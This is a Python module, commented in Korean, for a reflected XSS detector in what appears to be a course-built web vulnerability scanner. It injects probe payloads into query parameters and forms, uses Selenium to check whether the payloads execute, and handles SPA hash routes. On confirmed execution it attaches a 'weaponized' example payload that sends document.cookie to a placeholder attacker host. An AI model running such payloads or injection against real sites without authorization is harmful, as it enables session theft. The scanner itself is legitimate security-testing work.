"""반사형(Reflected) XSS 탐지기 (5주차).

주입한 페이로드가 응답에 어떻게 반영되는지 실제 브라우저(Selenium)로 확인한다.
단순히 문자열이 되돌아오는지가 아니라, 브라우저가 그것을 **실행 가능한 형태로
파싱/실행했는지**를 DOM 과 JS 실행 부작용으로 판정한다 (docs/vuln-scenarios.md 기준).

신호 3단계 (신뢰도 순):
  1. reflected-executed : 주입 스크립트가 실제로 실행됨 (window 마커 설정)  → 강력
  2. reflected-parsed   : 주입 태그가 DOM 요소로 파싱됨 (실행 전이지만 주입 성립) → 강함
  3. (escaped/미반영)    : 이스케이프되었거나 반영 안 됨 → 취약 아님, Finding 없음

alert() 대신 window 전역 마커를 쓰는 이유: 다이얼로그가 자동화를 멈추기 때문.
"""

from __future__ import annotations

import time
from urllib.parse import urlsplit

from ..core.finding import VULN_XSS, Evidence, Finding
from ..core.urls import set_query_param
from .base import Detector, InjectionTarget
from .xss_oracle import make_probe, observe
from . import xss_oracle


def _is_spa_route(url: str) -> bool:
    """URL 이 Angular 류 해시 라우트(#/...)를 담고 있나 — DOM XSS 를 라우트 뷰에서 구동."""
    return urlsplit(url).fragment.startswith("/")


class XSSDetector(Detector):
    vuln_type = VULN_XSS

    def __init__(self, settle: float = 0.6, spa_settle: float = 3.0,
                 spa_polls: int = 6) -> None:
        self.settle = settle        # 페이로드 반영 후 렌더링 대기(초)
        # SPA 해시 라우트는 라우팅→비동기 렌더가 느려 단발 settle 로는 놓친다.
        # 총 spa_settle 초를 spa_polls 번 나눠 폴링하며 오라클을 재확인한다.
        self.spa_settle = spa_settle
        self.spa_polls = spa_polls

    # --- 페이로드/마커 ------------------------------------------------------

    def _make_probe(self) -> tuple[str, str, str, str]:
        """하위호환 shim: 공용 오라클 make_probe() 결과를 (marker,tag,exec_prop,payload)로."""
        p = make_probe()
        return p.marker, p.tag, p.exec_prop, p.payload

    # --- 탐지 ---------------------------------------------------------------

    def run(self, session, target: InjectionTarget) -> list[Finding]:
        probe = make_probe()
        payload = probe.payload

        res = None  # SPA 라우트 경로는 구동 중 폴링으로 res 를 직접 채운다
        try:
            if target.kind == "query":
                inject_url = set_query_param(target.url, target.param, payload)
                where = inject_url
                if _is_spa_route(inject_url):
                    # SPA 라우트 뷰 구동 + 비동기 렌더 폴링 (서버 반영형과 달리 라우팅 필요)
                    res = self._drive_spa(session.driver, inject_url, probe)
                else:
                    session.get(inject_url)
                    if self.settle:
                        time.sleep(self.settle)
            elif target.kind == "form":
                where = self._submit_form(session, target, payload)
                if self.settle:
                    time.sleep(self.settle)
            else:
                return []
        except Exception as exc:  # noqa: BLE001 - 개별 대상 실패는 기록만
            return [
                Finding(
                    vuln_type=self.vuln_type,
                    location={"url": target.url, "method": target.method, "param": target.param},
                    signal="error",
                    confidence=0.0,
                    evidence=Evidence(request=f"{target.method} {target.url} [{target.param}]",
                                      detail={"error": str(exc)[:200]}),
                )
            ]

        # 공용 오라클로 '실제 실행/파싱'을 결정론 판정(반사형=현재 로드된 페이지 관찰).
        if res is None:
            res = observe(session.driver, probe)
        if res.executed:
            signal, confidence = "reflected-executed", 0.95
        elif res.parsed:
            signal, confidence = "reflected-parsed", 0.8
        else:
            # 반영 안 됐거나 이스케이프됨 → 취약 아님 (오탐 방지: Finding 없음)
            return []

        parsed, reflected_raw, excerpt = res.parsed_count, res.reflected_raw, res.excerpt
        # 완성형 PoC: XSS 는 curl 이 아니라 '브라우저에서 실행'되는 것이 재현이다.
        # 실행이 확인된 경우, 무기화(쿠키/토큰 외부 전송) 예시 페이로드를 함께 제시.
        complete_poc = None
        if res.executed:
            weaponized = ("\"'><img src=x onerror=\""
                          "new Image().src='//ATTACKER.example/c?'+encodeURIComponent(document.cookie)\">")
            complete_poc = {
                "type": "xss",
                "browser_url": where,   # 이 URL 을 브라우저로 열면 주입 스크립트가 실행됨(실측)
                "weaponized": weaponized,
                "note": ("브라우저에서 위 URL 을 열면 주입 스크립트가 실행됨(실측: window 마커 HIT). "
                         "완성형 공격은 아래처럼 쿠키/세션 토큰을 공격자 서버로 전송한다."),
            }
        return [
            Finding(
                vuln_type=self.vuln_type,
                location={"url": target.url, "method": target.method, "param": target.param},
                signal=signal,
                confidence=confidence,
                evidence=Evidence(
                    request=f"{target.method} {where} [{target.param}]",
                    response_excerpt=excerpt,
                    detail={
                        "payload": payload,
                        "dom_parsed_count": parsed,
                        "script_executed": res.executed,
                        "raw_reflected": reflected_raw,
                        **({"complete_poc": complete_poc} if complete_poc else {}),
                    },
                ),
                repro_steps=[
                    f"{target.param} 파라미터에 페이로드 주입: {payload}",
                    f"대상 로드: {where}",
                    "DOM 파싱/스크립트 실행 여부 확인 (window 마커 / getElementsByTagName)",
                ],
            )
        ]

    # --- SPA 해시 라우트 구동 ----------------------------------------------

    def _drive_spa(self, driver, url: str, probe):
        """SPA 해시 라우트 뷰를 구동하고 비동기 렌더를 폴링하며 오라클로 관찰.

        1) 앱 문서(해시 제거 URL)를 먼저 로드 — 라우터/번들이 초기화되게.
        2) location.href 로 해시 라우트를 설정 — 같은 문서 내 hashchange 가 라우팅을
           트리거하므로 driver.get(동일문서+해시) 이 무반응인 드라이버에서도 동작한다.
        3) 총 spa_settle 초를 나눠 폴링: 실행(executed) 즉시 확정, 없으면 파싱 보관.
        반환: 최선의 OracleResult (실행 > 파싱 > 마지막 관찰).
        """
        base_doc = url.split("#", 1)[0]
        try:
            driver.get(base_doc)
        except Exception:  # noqa: BLE001 - 문서 로드 실패는 폴링에서 '신호 없음'으로 귀결
            pass
        if self.settle:
            time.sleep(self.settle)
        try:
            driver.execute_script("window.location.href = arguments[0];", url)
        except Exception:  # noqa: BLE001 - JS 불가 시 일반 내비게이트로 폴백
            try:
                driver.get(url)
            except Exception:  # noqa: BLE001
                pass
        step = max(0.2, self.spa_settle / max(1, self.spa_polls))
        best = None
        for _ in range(self.spa_polls):
            time.sleep(step)
            r = observe(driver, probe)
            if r.executed:
                return r
            if r.hit and best is None:
                best = r
        return best or observe(driver, probe)

    # --- 폼 주입 (best-effort) ---------------------------------------------

    def _submit_form(self, session, target: InjectionTarget, payload: str) -> str:
        from selenium.webdriver.common.by import By

        page = target.page_url or target.url
        session.get(page)
        driver = session.driver
        field = driver.find_element(By.NAME, target.param)
        field.clear()
        field.send_keys(payload)
        if target.submit_selector:
            driver.find_element(By.CSS_SELECTOR, target.submit_selector).click()
        else:
            # 제출 버튼 미지정 시 폼 자체를 제출
            driver.execute_script("arguments[0].form && arguments[0].form.submit();", field)
        return driver.current_url

    # --- 근거 발췌 ----------------------------------------------------------

    @staticmethod
    def _excerpt(src: str, marker: str, span: int = 80) -> str:
        return xss_oracle._excerpt(src, marker, span)
